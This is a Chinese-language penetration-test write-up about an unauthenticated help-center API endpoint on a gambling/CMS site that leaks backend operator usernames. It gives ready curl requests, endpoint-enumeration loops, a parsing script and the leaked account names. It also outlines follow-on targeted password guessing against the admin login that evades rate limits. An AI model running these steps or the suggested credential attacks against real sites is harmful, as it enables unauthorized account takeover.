# 帮助中心 /api/helpCenter/list 端点级白名单漏网 —— 零凭据回显内部 CMS 操作员账号

## 适用面 / 产品特征
- 自研博彩 / CMS 站群的帮助中心模块，接口形如 `GET /api/helpCenter/list`
- 统一响应包装：`{"code":0,"message":"操作成功","data":[...]}`
- 节点字段族：`id / pid / title / content / type / sort / logo / createBy / createTime / updateBy`
- `type` 常见取值 `menu`（栏目）与 `content`（正文节点）
- 鉴权由 `/api/**` 前缀上的**统一过滤器**负责，但 `/list` 这条被误列进前端展示白名单

## 前置条件
- 目标可达；**无需任何账号 / Cookie / Authorization / Token**
- 仅需在客户端设置前端公开的设备头族与普通浏览器头：`client-type: web`、`lang: zh-CN`、Chrome UA、`Origin` / `Referer` 指向本站
- 建议 `curl --noproxy '*'`（本机有 HTTP 代理时避免流量被改写出错）与 `--http1.1`（与已记录证据保持一致）

## 一、主请求（命中）
```bash
H='<TARGET_HOST>'          # 例如目标主站的同源业务域，不带 https://
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' --http1.1 -D headers_list.txt \
  "https://${H}/api/helpCenter/list" \
  -H "User-Agent: ${UA}" \
  -H 'Accept: application/json, text/plain, */*' \
  -H "Origin: https://${H}" \
  -H "Referer: https://${H}/" \
  -H 'client-type: web' \
  -H 'lang: zh-CN' \
  -o body_helpcenter.json

wc -c body_helpcenter.json
```

实测回显（首节点，节选）：
```json
{"code":0,"message":"操作成功","data":[
  {"id":51,"pid":null,"title":"关于我们","content":"","type":"menu","sort":1,
   "logo":null,"createBy":"admin555","createTime":1662390127000,"updateBy":"wudu002", ...}
]}
```

## 二、判据（三条同时成立才算命中）
1. `HTTP/1.1 200`，`Content-Type: application/json`
2. body 顶层 `code == 0`（或同族等价的成功码）+ `message == "操作成功"`
3. `data[]` 中**每条**节点都带 `createBy` / `updateBy`，且值为人类可读的操作员用户名

本例实测：18 个节点（4 个 `menu` + 14 个 `content`），59212 字节；
- `createBy`: `admin555`×6 / `oldman`×9 / `admin333`×2 / `three`×1
- `updateBy`: `wudu002`×18（全部节点）
- 去重后共 **5 个后台操作员账号**：`admin555`、`wudu002`、`oldman`、`three`、`admin333`

## 三、端点级负控（必做，防「整段前缀鉴权失效」误判）
把 `list` 换成同前缀下的随机假叶子：
```bash
curl -sk --noproxy '*' "https://${H}/api/helpCenter/zzq39849a2" -w '\n%{http_code} %{size_download}\n'
```
实测预期：
```
HTTP 200 / 86B
{"code":401,"message":"您的登录会话已过期，请重新登录","succeed":false}
```
判读：
- 假叶子 401 + `/list` 200 出数据 ⇒ **端点级白名单漏网**（本条的定性）
- 假叶子也 200 出业务数据 ⇒ 整段 `/api/helpCenter` 前缀鉴权失效，结论要按「前缀级未授权」重写，别再声称是白名单问题

## 四、去重统计脚本
```bash
python3 - <<'PY'
import json, collections
d = json.load(open('body_helpcenter.json'))['data']
print('nodes =', len(d), '| types =', collections.Counter(n.get('type') for n in d))
c = collections.Counter()
for n in d:
    for k in ('createBy', 'updateBy'):
        if n.get(k):
            c[(k, n[k])] += 1
for (k, v), num in sorted(c.items(), key=lambda x: -x[1]):
    print(f'{k:9s} {v:20s} {num}')
print('unique operator accounts =', sorted({v for _, v in c}))
PY
```

## 五、同族端点普查（找其余漏网方法）
```bash
for p in list page pageList getList detail info; do
  printf '%-10s ' "$p"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
    "https://${H}/api/helpCenter/${p}"
done
```
判读：`200` 且体积明显 >1KB ⇒ 疑似放行；`200` 且 ≈86B（`code:401`）⇒ 被统一过滤器拦住；
非 `/api` 路径的 200 一律先怀疑 SPA catch-all（见下）。

## 六、失败时的常见原因（逐个排除，别急着下"不存在"结论）
| 现象 | 含义 / 处理 |
|---|---|
| 200 + ≈86B 的 `{"code":401,...}` | 该部署已把 `/list` 移出白名单，或版本不同；本条不成立 |
| 200 + 大体积 `text/html`（SPA 首页） | 路径没落到 API 网关，被前端 catch-all 吞掉，**属 200 假阳性**；先核对路径前缀与 Host |
| 404 / 405 | 接口名不同：同族可能叫 `/api/helpCenter/page`、`/getList`、`/listAll`；按第五节词表扫 |
| 200 有数据但只有 `createTime` 无 `createBy/updateBy` | 该租户裁掉了审计字段；泄露面不存在，本条不成立 |
| 返回 gzip 乱码 | 加 `--compressed` 或用 python requests |
| 本机有代理导致超时/证书异常 | 一律加 `--noproxy '*'`；必要时用 `--resolve` 固定源站 |

## 七、影响与后续利用
1. 零会话即可枚举后台操作员用户名 → 直接服务「后台暴露面 / 后台权限」目标；
2. 与同站登录/注册接口的**账号存在性 oracle** 叠加：先用 oracle 判账号是否存在，再对后台登录入口做定向口令强度验证（避免盲爆触发频控）；
3. 同一响应还下发用户协议、隐私条款、游戏规则等 14 篇正文全文（属公开内容，影响低）；
4. 定级 **low**：泄露的是用户名而非口令/密钥，且无写操作。

## 八、本次边界（未做的事）
- 未对泄露账号做任何口令尝试、未做口令强度验证
- 未批量枚举真实用户、未提交任何资金动作、未访问第三方域

## 九、判据陷阱复盘
- **不要把「200 有 body」当命中**：该站非 `/api` 路径有 SPA 兜底，200 + 大 HTML 是假的。
- **不要省掉假叶子负控**：没有 `/api/helpCenter/<random>` 的 401 对照，就无法把"端点白名单漏"与"整段鉴权失效"区分开，定性和修复建议会完全不同。
- **审计字段才是重点**：这类列表接口的 `content/title` 往往是公开文案（低价值），真正的增量是 `createBy/updateBy/createTime` 这类后端审计字段被原样吐给前端。